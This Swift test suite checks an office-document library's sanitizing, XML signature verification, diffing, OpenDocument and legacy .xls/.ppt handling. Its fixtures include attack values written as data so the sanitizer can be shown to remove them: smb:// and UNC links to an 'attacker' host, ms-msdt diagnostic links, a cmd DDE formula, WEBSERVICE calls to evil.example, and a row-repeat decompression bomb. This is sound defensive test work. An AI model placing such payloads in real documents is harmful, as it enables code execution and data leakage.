import Foundation
import Testing
@testable import SwiftDOCX
@testable import SwiftOffice
@testable import SwiftOfficeCore
@testable import SwiftOfficeRender
@testable import SwiftPPTX
@testable import SwiftXLSX

@Suite("Sanitizing, signatures, differences, OpenDocument and .xls")
struct SanitizerSignatureAndDiffTests {
    @Test("Maximum CDR strips unmodeled parts, vanishes hidden runs, converts macros, and blocks unsafe links")
    func maximumCleanRoomCDRWordVsStrict() throws {
        let customXML = SwiftOfficeCore.XMLElement("customSmartTag", children: [.text("unmodeled")])
        var rawWord = WordDocument(
            blocks: [
                .paragraph(WordParagraph(content: [
                    .text(WordRun("Public ", hyperlink: "smb://attacker/share/leak")),
                    .text(WordRun("Diag ", hyperlink: "ms-msdt:/id PCWDiagnostic /more")),
                    .text(WordRun("UNC", hyperlink: "\\\\attacker\\share\\payload"))
                ])),
                .preserved(WordPreservedElement(plainText: "unmodeled", xml: customXML))
            ],
            comments: [WordComment(id: 1, author: "Reviewer", blocks: [.paragraph("Draft note")])],
            properties: DocumentProperties(title: "Secret Draft", author: "Alice"),
            variant: .docm
        )
        rawWord.properties.customProperties["Classification"] = .string("INTERNAL")

        var pkg = try OPCPackage(data: rawWord.data())
        pkg.setBinaryPart("/customXml/item1.xml", contentType: "application/xml", data: Data("<secret/>".utf8))
        if var docXML = try pkg.xmlPart("/word/document.xml") {
            let wNS = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
            let hiddenRun = try XMLTreeParser.parse(
                "<w:r xmlns:w=\"\(wNS)\"><w:rPr><w:vanish/></w:rPr><w:t>SECRET_VANISHED</w:t></w:r>"
            ).root
            let prevChildren = docXML.root.firstChild(localName: "body")?.firstChild(localName: "p")?.elementChildren ?? []
            let firstPara = SwiftOfficeCore.XMLElement("w:p", elements: prevChildren + [hiddenRun])
            var rest = Array((docXML.root.firstChild(localName: "body")?.elementChildren ?? []).dropFirst())
            rest.insert(firstPara, at: 0)
            docXML.root = SwiftOfficeCore.XMLElement(
                "w:document",
                attributes: docXML.root.attributes,
                children: [.element(SwiftOfficeCore.XMLElement("w:body", elements: rest))]
            )
            try pkg.setXMLPart(
                "/word/document.xml",
                contentType: OfficePackageVariant.docm.mainContentType,
                document: docXML
            )
        }

        let imported = try OfficeDocument(data: try pkg.serialize(), allowMacros: true)
        #expect(imported.variant == .docm)
        let (strictDoc, strictReport) = try imported.sanitized(options: .strict)
        #expect(!strictReport.rebuiltFile && strictReport.removedUnsupportedItems == 0 && strictDoc.variant == .docm)

        let (govDoc, govReport) = try imported.sanitized(options: .maximum)
        #expect(govReport.rebuiltFile && govReport.removedUnsupportedItems >= 1)
        #expect(govReport.removedHiddenItems >= 1 && govReport.removedComments == 1)
        #expect(govReport.removedExternalLinks == 3 && govReport.clearedMetadataFields >= 3 && govDoc.variant == .docx)

        let cleanBytes = try govDoc.data()
        let reopened = try OfficeDocument(data: cleanBytes)
        #expect(reopened.format == .word && !reopened.plainText().contains("SECRET_VANISHED"))
        #expect(!(try OPCPackage(data: cleanBytes)).hasPart("/customXml/item1.xml"))
    }

    @Test("Maximum CDR converts .xlsm/.pptm, drops veryHidden sheets, notes, comments, and unsafe links")
    func maximumCleanRoomCDRExcelAndPowerPoint() throws {
        var visible = Worksheet(name: "Public")
        visible["A1"] = Cell(.text("SMB"), hyperlink: "smb://attacker/share/book")
        visible["A2"] = Cell(.text("MSDT"), hyperlink: "ms-msdt:/id PCWDiagnostic")
        visible["A3"] = Cell(.text("UNC"), hyperlink: "\\\\attacker\\share\\payload")
        visible.comments[try CellAddress("A1")] = CellComment(author: "Sec", text: "Audit")
        var secretSheet = Worksheet(name: "Classified", rows: [["HiddenKey", 999]])
        secretSheet.visibility = .veryHidden

        var xlsm = OfficeDocument(Workbook(
            sheets: [visible, secretSheet],
            properties: DocumentProperties(author: "Analyst"),
            variant: .xlsm
        ))
        let xlsReport = try xlsm.sanitize(options: .maximum)
        #expect(xlsReport.rebuiltFile && xlsReport.removedHiddenItems >= 1)
        #expect(xlsReport.removedComments == 1 && xlsReport.removedExternalLinks == 3 && xlsm.variant == .xlsx)
        let reopenedBook = try Workbook(data: try xlsm.data())
        #expect(reopenedBook.sheets.map(\.name) == ["Public"])
        #expect(reopenedBook.sheets[0]["A1"]?.hyperlink == nil && reopenedBook.sheets[0]["A3"]?.hyperlink == nil)

        let slide = Slide(
            title: "Briefing",
            elements: [
                .textBox(TextBox(TextBody("SMB"), hyperlink: .url("smb://attacker/share/deck"))),
                .shape(AutoShape(.rectangle, text: TextBody("MSDT"), hyperlink: .url("ms-msdt:/id PCWDiagnostic"))),
                .shape(AutoShape(.ellipse, text: TextBody("UNC"), hyperlink: .url("\\\\attacker\\share\\payload"))),
                .preserved(PreservedElement(name: "customExt", xml: SwiftOfficeCore.XMLElement("ext")))
            ],
            notes: SpeakerNotes("Confidential speaker talking points"),
            comments: [SlideComment(author: "Lead", text: "Internal comment")]
        )
        var pptm = OfficeDocument(Presentation(
            properties: DocumentProperties(title: "Internal Deck"),
            slides: [slide],
            variant: .pptm
        ))
        let pptReport = try pptm.sanitize(options: .maximum)
        #expect(pptReport.rebuiltFile && pptReport.removedSpeakerNotes == 1)
        #expect(pptReport.removedComments == 1 && pptReport.removedExternalLinks == 3)
        #expect(pptReport.removedUnsupportedItems == 1 && pptm.variant == .pptx)
        let reopenedDeck = try Presentation(data: try pptm.data())
        #expect(reopenedDeck.slides[0].notes == nil && reopenedDeck.slides[0].comments.isEmpty)
        #expect(reopenedDeck.slides[0].elements.count == 3)
    }

    @Test("Cryptographic RSA-2048 PKCS#1 v1.5 SHA-256 XML-DSig verification and tamper detection")
    func cryptographicRSA2048XMLDSigVerificationAndNegativeTampering() throws {
        let baseBytes = try SignatureFixture.onlyMainPart(of: WordDocument(blocks: [.paragraph("Signed Government Record 明石市")]))
        let built = try Self.makeSignedOOXMLArchive(
            baseArchiveBytes: baseBytes,
            algorithmURI: "http://www.w3.org/2001/04/xmldsig-more#rsa-sha256",
            certBase64: Self.rsaCertBase64,
            signer: Self.signRSAPKCS1v15SHA256
        )
        let validReport = try OfficeDocument.inspect(data: built.archiveData)
        #expect(validReport.verifiedSignatures == 1 && validReport.failedSignatures == 0)
        #expect(validReport.verifiedSignatureDigests == 3 && validReport.failedSignatureDigests == 0)
        #expect(validReport.signerSubjects == ["SwiftOffice Gov RSA Signer"])

        var flippedSig = built.signatureBytes
        flippedSig[0] ^= 0x01
        let badSigXML = built.signatureXML.replacingOccurrences(
            of: Data(built.signatureBytes).base64EncodedString(),
            with: Data(flippedSig).base64EncodedString()
        )
        var badSigArchive = try ZIPArchive(data: baseBytes)
        badSigArchive.entries.append(ZIPEntry(path: "_xmlsignatures/sig1.xml", data: Data(badSigXML.utf8)))
        let badSigReport = try OfficeDocument.inspect(data: try badSigArchive.serialize())
        #expect(badSigReport.verifiedSignatures == 0 && badSigReport.failedSignatures == 1)
        #expect(badSigReport.failedSignatureDigests == 0)

        var tamperedArchive = try ZIPArchive(data: built.archiveData)
        if let idx = tamperedArchive.entries.firstIndex(where: { $0.path == "word/document.xml" }) {
            let origXML = String(decoding: try tamperedArchive.entries[idx].decodedData(), as: UTF8.self)
            let alteredXML = origXML.replacingOccurrences(of: "Signed Government Record", with: "FORGED RECORD")
            tamperedArchive.entries[idx] = ZIPEntry(path: "word/document.xml", data: Data(alteredXML.utf8))
        }
        let tamperedPartReport = try OfficeDocument.inspect(data: try tamperedArchive.serialize())
        #expect(tamperedPartReport.verifiedSignatures == 0 && tamperedPartReport.failedSignatures == 1)
        #expect(tamperedPartReport.failedSignatureDigests == 1)
    }

    @Test("Cryptographic ECDSA P-256 SHA-256 XML-DSig verification and bit-flip rejection")
    func cryptographicECDSAP256XMLDSigVerification() throws {
        let baseBytes = try SignatureFixture.onlyMainPart(of: WordDocument(blocks: [.paragraph("ECDSA P-256 Signed Package")]))
        let built = try Self.makeSignedOOXMLArchive(
            baseArchiveBytes: baseBytes,
            algorithmURI: "http://www.w3.org/2001/04/xmldsig-more#ecdsa-sha256",
            certBase64: Self.ecdsaCertBase64,
            signer: Self.signECDSAP256SHA256
        )
        let report = try OfficeDocument.inspect(data: built.archiveData)
        #expect(report.verifiedSignatures == 1 && report.failedSignatures == 0)
        #expect(report.verifiedSignatureDigests == 3 && report.failedSignatureDigests == 0)
        #expect(report.signerSubjects == ["SwiftOffice Gov ECDSA Signer"])

        var flipped = built.signatureBytes
        flipped[31] ^= 0x80
        let badXML = built.signatureXML.replacingOccurrences(
            of: Data(built.signatureBytes).base64EncodedString(),
            with: Data(flipped).base64EncodedString()
        )
        var badArchive = try ZIPArchive(data: baseBytes)
        badArchive.entries.append(ZIPEntry(path: "_xmlsignatures/sig1.xml", data: Data(badXML.utf8)))
        let badReport = try OfficeDocument.inspect(data: try badArchive.serialize())
        #expect(badReport.verifiedSignatures == 0 && badReport.failedSignatures == 1)
    }

    @Test("Myers LCS diff emits 1 added entry on front insertion in 10-paragraph Word doc, plus Excel & PPTX")
    func myersLCSStructuralDiffAcrossWordExcelAndPowerPoint() throws {
        let baseBlocks = (1 ... 10).map { WordBlock.paragraph("Clause \($0)") }
        let wordA = OfficeDocument(WordDocument(blocks: baseBlocks))
        let wordB = OfficeDocument(WordDocument(blocks: [.paragraph("Clause 0 (Preamble)")] + baseBlocks))
        let wordDiff = wordA.diff(against: wordB)
        #expect(wordDiff.entries.count == 1 && wordDiff.entries[0].kind == .added && wordDiff.entries[0].path == "block[1]")

        var sheetA = Worksheet(name: "Q1_Rev", rows: [["Item", "Amount"], ["License", 100], ["Support", 50]])
        sheetA.tables = [
            SpreadsheetTable(name: "Deals", sheetName: "Q1_Rev", range: try CellRange("A1:B3"), columnNames: ["Item", "Amount"])
        ]
        var sheetB = Worksheet(name: "Q1_Revenue", rows: [["Item", "Amount"], ["License", 100], ["Support", 75]])
        sheetB.tables = [
            SpreadsheetTable(name: "Deals", sheetName: "Q1_Revenue", range: try CellRange("A1:B4"), columnNames: ["Item", "Amount"])
        ]
        let extraSheet = Worksheet(name: "Summary", rows: [["Total", 175]])
        let bookDiff = OfficeDocument(Workbook(sheets: [sheetA]))
            .diff(against: OfficeDocument(Workbook(sheets: [sheetB, extraSheet])))
        #expect(bookDiff.entries.contains { $0.path == "sheet.Q1_Rev.name" && $0.kind == .modified })
        #expect(bookDiff.entries.contains { $0.path == "Q1_Revenue!B3" && $0.kind == .modified })
        #expect(bookDiff.entries.contains { $0.path == "Q1_Revenue!table.Deals" && $0.kind == .modified })
        #expect(bookDiff.entries.contains { $0.path == "sheet.Summary" && $0.kind == .added })

        let slidesA = (1 ... 4).map { Slide(title: "Slide \($0)") }
        var slidesB = slidesA
        slidesB.insert(Slide(title: "Inserted Executive Summary"), at: 1)
        let deckDiff = OfficeDocument(Presentation(slides: slidesA))
            .diff(against: OfficeDocument(Presentation(slides: slidesB)))
        #expect(deckDiff.entries.count == 1 && deckDiff.entries[0].kind == .added && deckDiff.entries[0].path == "slide[2]")
    }

    @Test("Sparse ODF XFD1048576 < 50 KB, 3D Sheet1:Sheet3!A1:A10 OpenFormula, and TAX_2026 / ZZZ2026 defined names")
    func sparseODFXFD1048576ThreeDOpenFormulaAndDefinedNames() throws {
        let odf3D = OpenFormulaConverter.toOpenFormula(
            "SUM(Sheet1:Sheet3!A1:A10) + ZZZ2026",
            definedNames: ["TAX_2026", "ZZZ2026"]
        )
        #expect(odf3D.contains("[$Sheet1.A1:$Sheet3.A10]") && odf3D.contains("ZZZ2026") && !odf3D.contains("[.ZZZ2026]"))
        #expect(OpenFormulaConverter.toExcelFormula(odf3D) == "SUM(Sheet1:Sheet3!A1:A10) + ZZZ2026")

        var s1 = Worksheet(name: "Sheet1")
        s1["A1"] = 10
        let farCorner = try CellAddress(row: 1_048_576, column: 16_384)
        s1[farCorner] = "XFD1048576-Marker"
        var s2 = Worksheet(name: "Sheet2")
        s2["A1"] = 20
        var s3 = Worksheet(name: "Sheet3")
        s3["A1"] = 30
        s3["B1"] = Cell(.blank, formula: "SUM(Sheet1:Sheet3!A1:A10) * (1 + TAX_2026)")

        let odsData = try OpenDocumentCodec.writeWorkbook(
            Workbook(sheets: [s1, s2, s3], definedNames: ["TAX_2026": "0.10"])
        )
        #expect(odsData.count < 50_000)
        let odsZip = try ZIPArchive(data: odsData)
        let contentEntry = try #require(odsZip.entries.first { $0.path == "content.xml" })
        let contentXML = String(decoding: try contentEntry.decodedData(), as: UTF8.self)
        #expect(contentXML.contains("table:number-rows-repeated") && contentXML.contains("table:number-columns-repeated"))

        var reopened = try OfficeDocument(data: odsData)
        reopened.recalculate()
        guard case .spreadsheet(let reloadedBook) = reopened else {
            Issue.record("Expected spreadsheet from .ods")
            return
        }
        #expect(reloadedBook.definedNames["TAX_2026"] == "0.10")
        #expect(reloadedBook.sheets[0][farCorner]?.value == .text("XFD1048576-Marker"))
        #expect(reloadedBook.sheets[2]["B1"]?.formula == "SUM(Sheet1:Sheet3!A1:A10) * (1 + TAX_2026)")
        #expect(reloadedBook.sheets[2]["B1"]?.value == .number(66))
    }

    @Test("Legacy BIFF8 split UTF-16LE across CONTINUE, CP932 CODEPAGE, VelvetSweatshop, macro block & encrypted XLSX")
    func legacyBIFF8SplitUTF16CP932VelvetSweatshopMacroBlockAndEncryptedConvert() throws {
        let cleanBIFF = try Self.makeVelvetSweatshopBIFF8CFB(includeMacroSheet: false)
        let imported = try OfficeDocument(data: cleanBIFF)
        guard case .spreadsheet(let wb) = imported else {
            Issue.record("Expected spreadsheet from BIFF8 .xls")
            return
        }
        #expect(wb.sheets.map(\.name) == ["売上"])
        #expect(wb.sheets[0]["A1"]?.value == .text("魚住町BIFF8") && wb.sheets[0]["B1"]?.value == .text("明石市"))

        let macroBIFF = try Self.makeVelvetSweatshopBIFF8CFB(includeMacroSheet: true)
        #expect(throws: OfficeError.self) {
            _ = try OfficeDocument(data: macroBIFF, allowMacros: false)
        }
        #expect(try OfficeDocument(data: macroBIFF, allowMacros: true).plainText().contains("魚住町BIFF8"))

        let encMacroOOXML = try OfficeDocument(
            Workbook(sheets: [Worksheet(name: "Macro")], variant: .xlsm)
        ).data(password: "MacroSecret!2026")
        #expect(throws: OfficeError.self) {
            _ = try OfficeDocument(data: encMacroOOXML, password: "MacroSecret!2026", allowMacros: false)
        }

        let encryptedXLSX = try imported.convertData(to: .xlsx, password: "secret")
        #expect(OOXMLCrypto.isEncryptedOOXML(encryptedXLSX))
        let decryptedXLSX = try OfficeDocument(data: encryptedXLSX, password: "secret")
        #expect(decryptedXLSX.plainText().contains("魚住町BIFF8") && decryptedXLSX.plainText().contains("明石市"))
    }

    @Test("Maximum CDR strips derived basedOn vanish styles, Excel DDE pipes, external formulas & orphaned pivots")
    func maximumCDRDerivedVanishExcelDDEExternalFormulasAndOrphanedPivots() throws {
        let baseWord = WordDocument(blocks: [.paragraph("Placeholder")])
        var pkg = try OPCPackage(data: baseWord.data())
        let wNS = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
        let stylesXML = """
        <?xml version="1.0" encoding="UTF-8" standalone="yes"?>
        <w:styles xmlns:w="\(wNS)">
          <w:style w:type="paragraph" w:styleId="BaseHidden">
            <w:name w:val="BaseHidden"/>
            <w:rPr><w:vanish/></w:rPr>
          </w:style>
          <w:style w:type="paragraph" w:styleId="ChildDerived">
            <w:name w:val="ChildDerived"/>
            <w:basedOn w:val="BaseHidden"/>
          </w:style>
        </w:styles>
        """
        let docXML = """
        <?xml version="1.0" encoding="UTF-8" standalone="yes"?>
        <w:document xmlns:w="\(wNS)"><w:body>
          <w:p><w:pPr><w:pStyle w:val="ChildDerived"/></w:pPr><w:r><w:t>DERIVED_SECRET</w:t></w:r></w:p>
          <w:p><w:r><w:t>PUBLIC_VISIBLE</w:t></w:r></w:p>
        </w:body></w:document>
        """
        pkg.setBinaryPart(
            "/word/styles.xml",
            contentType: "application/vnd.openxmlformats-officedocument.wordprocessingml.styles+xml",
            data: Data(stylesXML.utf8)
        )
        pkg.setBinaryPart(
            "/word/document.xml",
            contentType: OfficePackageVariant.docx.mainContentType,
            data: Data(docXML.utf8)
        )
        let wordIn = try OfficeDocument(data: try pkg.serialize())
        let (cleanWord, wordRep) = try wordIn.sanitized(options: .maximum)
        #expect(wordRep.removedHiddenItems >= 1)
        #expect(!cleanWord.plainText().contains("DERIVED_SECRET") && cleanWord.plainText().contains("PUBLIC_VISIBLE"))

        var pubSheet = Worksheet(name: "Public")
        pubSheet["A1"] = Cell(.blank, formula: "cmd|'/c calc.exe'!A0")
        pubSheet["A2"] = Cell(.blank, formula: "'https://evil.example/[Book.xlsx]Sheet1'!A1")
        pubSheet["A3"] = Cell(.blank, formula: "_xlfn.WEBSERVICE (\"https://evil.example/api\")")
        pubSheet["A4"] = Cell(.blank, formula: "HYPERLINK(\"ht\" & \"tps://evil.example/leak\", \"Go\")")
        pubSheet["A5"] = Cell(.blank, formula: "HYPERLINK(\"#Public!B1\", \"Internal\")")
        pubSheet.dataValidations = [
            DataValidation(ranges: [try CellRange("B1:B5")], type: .custom, formula1: "'[Ext.xlsx]Sheet1'!$A$1:$A$5")
        ]
        pubSheet.conditionalFormats = [
            ConditionalFormatRule(
                ranges: [try CellRange("C1:C5")],
                type: .expression,
                formulas: ["WEBSERVICE(\"https://evil.example/cf\")=\"1\""]
            )
        ]
        var hiddenSrc = Worksheet(name: "HiddenSrc", rows: [["Cat", "Amt"], ["A", 10]])
        hiddenSrc.visibility = .veryHidden
        let pivot = PivotTable(
            name: "OrphanPivot",
            sourceSheetName: "HiddenSrc",
            sourceRange: try CellRange("A1:B2"),
            targetSheetName: "Public",
            targetOrigin: try CellAddress("E1")
        )
        var excelDoc = OfficeDocument(Workbook(sheets: [pubSheet, hiddenSrc], pivotTables: [pivot]))
        let excelRep = try excelDoc.sanitize(options: .maximum)
        #expect(excelRep.removedExternalLinks == 6 && excelRep.removedHiddenItems >= 2)
        guard case .spreadsheet(let sanitizedBook) = excelDoc else {
            Issue.record("Expected sanitized spreadsheet")
            return
        }
        let outSheet = sanitizedBook.sheets[0]
        #expect(outSheet["A1"]?.formula == nil && outSheet["A2"]?.formula == nil)
        #expect(outSheet["A3"]?.formula == nil && outSheet["A4"]?.formula == nil)
        #expect(outSheet["A5"]?.formula != nil)
        #expect(outSheet.dataValidations.isEmpty && outSheet.conditionalFormats.isEmpty)
        #expect(sanitizedBook.pivotTables.isEmpty && sanitizedBook.sheets.map(\.name) == ["Public"])
    }

    @Test("XML-DSig rejects partial /docProps/core.xml-only signatures, tampered self-signed certs, and #WithComments")
    func xmlDSigRejectsPartialCoreOnlySignatureTamperedSelfSignedCertAndWithComments() throws {
        let baseBytes = try WordDocument(
            blocks: [.paragraph("Unsigned Body")],
            properties: DocumentProperties(title: "Signed Props Only")
        ).data()

        let partialArchive = try Self.makePartialCoreOnlySignedArchive(baseArchiveBytes: baseBytes)
        let partialReport = try OfficeDocument.inspect(data: partialArchive)
        #expect(partialReport.verifiedSignatureDigests == 2 && partialReport.failedSignatureDigests == 0)
        #expect(partialReport.verifiedSignatures == 0 && partialReport.failedSignatures == 1)

        var certDER = Array(try #require(Data(base64Encoded: Self.rsaCertBase64)))
        let needle = Array("RSA".utf8)
        for idx in 0 ... (certDER.count - needle.count) where Array(certDER[idx ..< (idx + needle.count)]) == needle {
            certDER[idx + 2] = 0x42 // "RSA" -> "RSB" in both issuer & subject, invalidating self-signature
        }
        let tamperedCertBuilt = try Self.makeSignedOOXMLArchive(
            baseArchiveBytes: baseBytes,
            algorithmURI: "http://www.w3.org/2001/04/xmldsig-more#rsa-sha256",
            certBase64: Data(certDER).base64EncodedString(),
            signer: Self.signRSAPKCS1v15SHA256
        )
        let tamperedCertReport = try OfficeDocument.inspect(data: tamperedCertBuilt.archiveData)
        #expect(tamperedCertReport.verifiedSignatures == 0 && tamperedCertReport.failedSignatures == 1)

        let cleanBuilt = try Self.makeSignedOOXMLArchive(
            baseArchiveBytes: baseBytes,
            algorithmURI: "http://www.w3.org/2001/04/xmldsig-more#rsa-sha256",
            certBase64: Self.rsaCertBase64,
            signer: Self.signRSAPKCS1v15SHA256
        )
        let withCommentsXML = cleanBuilt.signatureXML.replacingOccurrences(
            of: "<CanonicalizationMethod Algorithm=\"\(XMLCanonicalizer.c14n10URI)\"/>",
            with: "<CanonicalizationMethod Algorithm=\"\(XMLCanonicalizer.c14n10WithCommentsURI)\"/>"
        )
        var withCommentsZip = try ZIPArchive(data: baseBytes)
        withCommentsZip.entries.append(ZIPEntry(path: "_xmlsignatures/sig1.xml", data: Data(withCommentsXML.utf8)))
        let withCommentsReport = try OfficeDocument.inspect(data: try withCommentsZip.serialize())
        #expect(withCommentsReport.verifiedSignatures == 0 && withCommentsReport.failedSignatures == 1)
    }

    @Test("Legacy [MS-PPT] VBAInfoAtom macro detection & blocking, ODF repeat overflow & template opening, and large diff")
    func legacyPPTVBAInfoAtomMacroBlockingODFOverflowAndBoundedLargeDiff() throws {
        let pptMacroData = try Self.makePPTWithVBAInfoAtomCFB()
        let pptInspect = try OfficeDocument.inspect(data: pptMacroData)
        #expect(pptInspect.detectedFormat == .ppt && pptInspect.hasVBAMacros)
        #expect(throws: OfficeError.self) {
            _ = try OfficeDocument(data: pptMacroData, allowMacros: false)
        }
        _ = try OfficeDocument(data: pptMacroData, allowMacros: true)

        let baseODS = try OpenDocumentCodec.writeWorkbook(Workbook(sheets: [Worksheet(name: "S", rows: [["A"]])]))
        var odsZip = try ZIPArchive(data: baseODS)
        if let idx = odsZip.entries.firstIndex(where: { $0.path == "content.xml" }) {
            let xml = String(decoding: try odsZip.entries[idx].decodedData(), as: UTF8.self)
            let bomb = xml.replacingOccurrences(
                of: "<table:table-row>",
                with: "<table:table-row table:number-rows-repeated=\"9999999999999999999\">"
            )
            odsZip.entries[idx] = ZIPEntry(path: "content.xml", data: Data(bomb.utf8))
        }
        let bombData = try odsZip.serialize()
        #expect(throws: OfficeError.self) {
            _ = try OfficeDocument(data: bombData)
        }

        var merged = Worksheet(name: "S", rows: [["A", "B"], ["C", "D"]])
        merged.mergedRanges = [try CellRange("A1:B2")]
        var spanZip = try ZIPArchive(data: OpenDocumentCodec.writeWorkbook(Workbook(sheets: [merged])))
        let content = try #require(spanZip.entries.firstIndex { $0.path == "content.xml" })
        let spanXML = String(decoding: try spanZip.entries[content].decodedData(), as: UTF8.self)
            .replacingOccurrences(of: "-spanned=\"2\"", with: "-spanned=\"\(Int.max)\"")
        #expect(spanXML.contains("\(Int.max)"))
        spanZip.entries[content] = ZIPEntry(path: "content.xml", data: Data(spanXML.utf8))
        #expect(try OfficeDocument(data: spanZip.serialize()).plainText().contains("A"))

        let baseODT = try OpenDocumentCodec.writeWordDocument(WordDocument(blocks: [.paragraph("ODF Template")]))
        var ottZip = try ZIPArchive(data: baseODT)
        if let idx = ottZip.entries.firstIndex(where: { $0.path == "mimetype" }) {
            ottZip.entries[idx] = ZIPEntry(
                path: "mimetype",
                data: Data("application/vnd.oasis.opendocument.text-template".utf8),
                compress: false
            )
        }
        let ottData = try ottZip.serialize()
        #expect(try OfficeDocument(data: ottData, allowMacros: false).plainText().contains("ODF Template"))
        let allowedOTT = try OfficeDocument(data: ottData, allowMacros: true)
        #expect(allowedOTT.plainText().contains("ODF Template"))

        let largeA = OfficeDocument(WordDocument(blocks: (0 ..< 1_200).map { .paragraph("Alpha-\($0)") }))
        let largeB = OfficeDocument(WordDocument(blocks: (0 ..< 1_200).map { .paragraph("Beta-\($0)") }))
        let largeDiff = largeA.diff(against: largeB)
        #expect(!largeDiff.isIdentical && largeDiff.entries.count == 1_200)

        var hdrDocA = WordDocument(blocks: [.paragraph("Same Body")])
        hdrDocA.sections[0].firstPageHeader = [.paragraph("Header V1")]
        var hdrDocB = WordDocument(blocks: [.paragraph("Same Body")])
        hdrDocB.sections[0].firstPageHeader = [.paragraph("Header V2")]
        #expect(!OfficeDocument(hdrDocA).diff(against: OfficeDocument(hdrDocB)).isIdentical)

        let imgA = WordImage(image: ImageAsset(data: Data([1, 2, 3, 4]), formatHint: .png), width: 24, height: 24)
        let imgB = WordImage(image: ImageAsset(data: Data([1, 2, 3, 9]), formatHint: .png), width: 24, height: 24)
        let imgDocA = OfficeDocument(WordDocument(blocks: [.paragraph(WordParagraph(content: [.image(imgA)]))]))
        let imgDocB = OfficeDocument(WordDocument(blocks: [.paragraph(WordParagraph(content: [.image(imgB)]))]))
        #expect(!imgDocA.diff(against: imgDocB).isIdentical)
    }
}

extension SanitizerSignatureAndDiffTests {
    private struct SignedArchiveFixture {
        var archiveData: Data
        var signatureXML: String
        var signatureBytes: [UInt8]
    }

    private static func makePartialCoreOnlySignedArchive(baseArchiveBytes: Data) throws -> Data {
        var archive = try ZIPArchive(data: baseArchiveBytes)
        let coreRaw = try #require(archive.entries.first { $0.path == "docProps/core.xml" }).decodedData()
        let coreDigest = Data(OfficeCryptoPrimitives.hash(.sha256, coreRaw)).base64EncodedString()
        let coreCT = "application/vnd.openxmlformats-package.core-properties+xml"
        let c14nURI = XMLCanonicalizer.c14n10URI
        let objectXML = """
        <Object xmlns="http://www.w3.org/2000/09/xmldsig#" Id="idPackageObject"><Manifest>\
        <Reference URI="/docProps/core.xml?ContentType=\(coreCT)">\
        <DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>\
        <DigestValue>\(coreDigest)</DigestValue></Reference></Manifest></Object>
        """
        let parsedObj = try #require(
            try XMLTreeParser.parse(
                "<Signature xmlns=\"http://www.w3.org/2000/09/xmldsig#\">\(objectXML)</Signature>"
            ).root.firstChild(localName: "Object")
        )
        let canonicalObj = XMLCanonicalizer.canonicalize(
            parsedObj,
            inheritedNamespaces: ["": "http://www.w3.org/2000/09/xmldsig#"]
        )
        let objDigest = Data(OfficeCryptoPrimitives.hash(.sha256, canonicalObj)).base64EncodedString()
        let cleanCert = rsaCertBase64.filter { !$0.isWhitespace }
        let preSignXML = """
        <?xml version="1.0" encoding="UTF-8"?>
        <Signature xmlns="http://www.w3.org/2000/09/xmldsig#"><SignedInfo>\
        <CanonicalizationMethod Algorithm="\(c14nURI)"/>\
        <SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/>\
        <Reference URI="#idPackageObject">\
        <DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>\
        <DigestValue>\(objDigest)</DigestValue></Reference></SignedInfo>\
        <SignatureValue>PLACEHOLDER</SignatureValue>\
        <KeyInfo><X509Data><X509Certificate>\(cleanCert)</X509Certificate></X509Data></KeyInfo>\
        \(objectXML)</Signature>
        """
        let signedInfoEl = try #require(try XMLTreeParser.parse(preSignXML).root.firstChild(localName: "SignedInfo"))
        let canonicalSignedInfo = XMLCanonicalizer.canonicalize(
            signedInfoEl,
            inheritedNamespaces: ["": "http://www.w3.org/2000/09/xmldsig#"]
        )
        let sigBytes = try signRSAPKCS1v15SHA256(canonicalSignedInfo)
        let finalXML = preSignXML.replacingOccurrences(of: "PLACEHOLDER", with: Data(sigBytes).base64EncodedString())
        archive.entries.append(ZIPEntry(path: "_xmlsignatures/sig1.xml", data: Data(finalXML.utf8)))
        return try archive.serialize()
    }

    private static func makePPTWithVBAInfoAtomCFB() throws -> Data {
        func pptRec(_ verInst: UInt16, _ recType: UInt16, _ body: [UInt8]) -> [UInt8] {
            let len = UInt32(body.count)
            return [
                UInt8(verInst & 0xFF), UInt8(verInst >> 8),
                UInt8(recType & 0xFF), UInt8(recType >> 8),
                UInt8(len & 0xFF), UInt8((len >> 8) & 0xFF),
                UInt8((len >> 16) & 0xFF), UInt8((len >> 24) & 0xFF)
            ] + body
        }
        let vbaAtom = pptRec(0x0002, 0x0400, [1, 0, 0, 0, 1, 0, 0, 0, 2, 0, 0, 0])
        let vbaContainer = pptRec(0x000F, 0x03FF, vbaAtom)
        let stream = pptRec(0x000F, 0x03E8, vbaContainer)
        var cfb = CFBContainer()
        cfb.setStream(Data(stream), atPath: "PowerPoint Document")
        return try cfb.serialize()
    }

    private static func makeSignedOOXMLArchive(
        baseArchiveBytes: Data,
        algorithmURI: String,
        certBase64: String,
        signer: (Data) throws -> [UInt8]
    ) throws -> SignedArchiveFixture {
        var archive = try ZIPArchive(data: baseArchiveBytes)
        let relsRaw = try #require(archive.entries.first { $0.path == "_rels/.rels" }).decodedData()
        let docRaw = try #require(archive.entries.first { $0.path == "word/document.xml" }).decodedData()

        let relAlg = XMLCanonicalizer.relationshipTransformURI
        let c14nURI = XMLCanonicalizer.c14n10URI
        let mdssiNS = "http://schemas.openxmlformats.org/package/2006/digital-signature"
        let relTransformXML = "<Transform xmlns=\"http://www.w3.org/2000/09/xmldsig#\" Algorithm=\"\(relAlg)\">"
            + "<mdssi:RelationshipReference xmlns:mdssi=\"\(mdssiNS)\" SourceId=\"rId1\"/></Transform>"
        let transformedRels = try XMLCanonicalizer.applyRelationshipTransform(
            relsData: relsRaw,
            transformElement: try XMLTreeParser.parse(relTransformXML).root
        )
        let relsDigest = Data(OfficeCryptoPrimitives.hash(.sha256, transformedRels)).base64EncodedString()
        let docDigest = Data(OfficeCryptoPrimitives.hash(.sha256, docRaw)).base64EncodedString()
        let relsCT = "application/vnd.openxmlformats-package.relationships+xml"
        let docCT = OfficePackageVariant.docx.mainContentType

        let objectXML = """
        <Object xmlns="http://www.w3.org/2000/09/xmldsig#" Id="idPackageObject"><Manifest>\
        <Reference URI="/_rels/.rels?ContentType=\(relsCT)"><Transforms>\
        <Transform Algorithm="\(relAlg)">\
        <mdssi:RelationshipReference xmlns:mdssi="\(mdssiNS)" SourceId="rId1"/>\
        </Transform><Transform Algorithm="\(c14nURI)"/></Transforms>\
        <DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>\
